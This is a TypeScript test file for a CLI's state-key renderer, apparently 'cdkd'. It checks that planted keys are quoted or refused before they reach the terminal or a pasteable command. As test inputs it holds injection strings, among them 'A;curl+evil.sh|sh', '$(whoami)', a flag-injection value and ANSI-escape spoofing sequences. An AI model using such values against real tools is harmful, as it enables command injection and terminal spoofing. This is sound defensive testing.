import { describe, expect, it } from 'vite-plus/test';

import {
  DEFAULT_STATE_PREFIX,
  LOCK_FILE_SUFFIX,
  STATE_FILE_SUFFIX,
  describeStateKey,
  isPasteableIdent,
  parseStateKey,
} from '../../../src/cli/commands/state-file-keys.js';

const ESC = String.fromCharCode(27);
const CR = String.fromCharCode(13);

/** Mirrors the command `gc.ts` builds; keep in step by hand. */
function inspectHint(key: string): string {
  const { stack, region } = parseStateKey(key, STATE_FILE_SUFFIX, DEFAULT_STATE_PREFIX);
  const pasteable = isPasteableIdent(stack) && (region === undefined || isPasteableIdent(region));
  if (!pasteable) return '<no command offered>';
  return region === undefined
    ? `cdkd state show ${stack}`
    : `cdkd state show ${stack} --stack-region ${region}`;
}

describe('describeStateKey renders a planted key with a visible boundary (#3179 C)', () => {
  const PLANTED: Array<{ label: string; key: string; before: string }> = [
    {
      label: 'ANSI erase + carriage return',
      key: `cdkd/Prod${ESC}[2K${CR}SafeStack/us-east-1/state.json`,
      before: `Prod${ESC}[2K${CR}SafeStack (us-east-1)`,
    },
    {
      label: 'shell metacharacters',
      key: 'cdkd/A;curl+evil.sh|sh/us-east-1/state.json',
      before: 'A;curl+evil.sh|sh (us-east-1)',
    },
    {
      label: 'command substitution',
      key: 'cdkd/$(whoami)/us-east-1/state.json',
      before: '$(whoami) (us-east-1)',
    },
  ];

  for (const { label, key, before } of PLANTED) {
    it(`${label}: no longer renders as itself`, () => {
      const rendered = describeStateKey(key, STATE_FILE_SUFFIX, DEFAULT_STATE_PREFIX);
      expect(rendered, 'the planted segment reached the terminal unaltered').not.toBe(before);
      expect(rendered).toMatch(/^[ -~]*$/);
    });
  }

  it('a legitimate name and region still render byte-identically', () => {
    expect(
      describeStateKey('cdkd/MyStack/us-east-1/state.json', STATE_FILE_SUFFIX, DEFAULT_STATE_PREFIX)
    ).toBe('MyStack (us-east-1)');
    expect(
      describeStateKey('cdkd/Parent~Child/us-east-1/state.json', STATE_FILE_SUFFIX, DEFAULT_STATE_PREFIX)
    ).toBe('Parent~Child (us-east-1)');
    expect(
      describeStateKey('cdkd/MyStack/state.json', STATE_FILE_SUFFIX, DEFAULT_STATE_PREFIX)
    ).toBe('MyStack');
    expect(
      describeStateKey('cdkd/MyStack/us-east-1/lock.json', LOCK_FILE_SUFFIX, DEFAULT_STATE_PREFIX)
    ).toBe('MyStack (us-east-1)');
  });
});

describe('the pasteable-command reader (#3179 C, the third reader)', () => {
  it('refuses to build a command from a name carrying shell metacharacters', () => {
    expect(inspectHint('cdkd/A;curl+evil.sh|sh/us-east-1/state.json')).toBe('<no command offered>');
    expect(inspectHint('cdkd/$(whoami)/us-east-1/state.json')).toBe('<no command offered>');
  });

  it('refuses a name that is a FLAG, which sanitising alone does not catch', () => {
    const key = 'cdkd/--state-bucket=attacker/us-east-1/state.json';
    expect(
      describeStateKey(key, STATE_FILE_SUFFIX, DEFAULT_STATE_PREFIX),
      'precondition: this value is exactly the one sanitising leaves alone'
    ).toBe('--state-bucket=attacker (us-east-1)');
    expect(inspectHint(key)).toBe('<no command offered>');
  });

  it('the region conjunct is defence in depth, and is recorded as such', () => {
    expect(isPasteableIdent('--x')).toBe(false);
    expect(isPasteableIdent('us-east-1')).toBe(true);
  });

  it('a spoofing value comes back QUOTED, not merely stripped', () => {
    expect(
      describeStateKey(
        `cdkd/Prod${ESC}[2K${CR}Safe/us-east-1/state.json`,
        STATE_FILE_SUFFIX,
        DEFAULT_STATE_PREFIX
      )
    ).toBe('"Prod [2K Safe" (us-east-1)');
  });

  it('still offers the command for an ordinary key, in both layouts', () => {
    expect(inspectHint('cdkd/MyStack/us-east-1/state.json')).toBe(
      'cdkd state show MyStack --stack-region us-east-1'
    );
    expect(inspectHint('cdkd/MyStack/state.json')).toBe('cdkd state show MyStack');
  });

  it('an OVER-CAP name is refused — the half the regex cannot answer', () => {
    // 2000 exceeds `STACK_REF_MAX_CODE_POINTS` (1152), so only the length check can refuse it.
    const overCap = 'A'.repeat(2000);
    expect(isPasteableIdent('A'.repeat(64)), 'precondition: this shape is accepted').toBe(true);
    expect(isPasteableIdent(overCap)).toBe(false);
  });

  it('isPasteableIdent accepts the legitimate shapes and rejects the rest', () => {
    for (const ok of ['MyStack', 'Parent~Child', 'us-east-1', 'a.b_c-d', 'A1']) {
      expect(isPasteableIdent(ok), `${ok} should be pasteable`).toBe(true);
    }
    // Bash tilde expansion is positional: leading `~` and `a=~/x` expand, a medial `~` is inert.
    for (const bad of [
      '',
      '-x',
      '--flag',
      '~root',
      '~/x',
      '~-',
      'a=~/x',
      'a=b',
      'a b',
      'a;b',
      'a$b',
      `a${ESC}b`,
      'a"b',
      "a'b",
    ]) {
      expect(isPasteableIdent(bad), `${JSON.stringify(bad)} should NOT be pasteable`).toBe(false);
    }
  });
});

describe('parseStateKey keeps the split the heuristic already made (#3179 C)', () => {
  it('returns the parts rather than a string a caller has to re-parse', () => {
    expect(parseStateKey('cdkd/MyStack/us-east-1/state.json', STATE_FILE_SUFFIX, DEFAULT_STATE_PREFIX)).toEqual({
      stack: 'MyStack',
      region: 'us-east-1',
    });
    expect(parseStateKey('cdkd/MyStack/state.json', STATE_FILE_SUFFIX, DEFAULT_STATE_PREFIX)).toEqual({
      stack: 'MyStack',
    });
  });

  it('parts are RAW — the sanitising belongs to the renderer, not the split', () => {
    const { stack } = parseStateKey(
      `cdkd/Prod${ESC}[2K/us-east-1/state.json`,
      STATE_FILE_SUFFIX,
      DEFAULT_STATE_PREFIX
    );
    expect(stack).toBe(`Prod${ESC}[2K`);
  });

  it('the nested-prefix legacy case the heuristic deliberately keeps still works', () => {
    expect(
      parseStateKey('cdkd/team-a/MyStack/state.json', STATE_FILE_SUFFIX, DEFAULT_STATE_PREFIX)
    ).toEqual({ stack: 'MyStack' });
  });
});
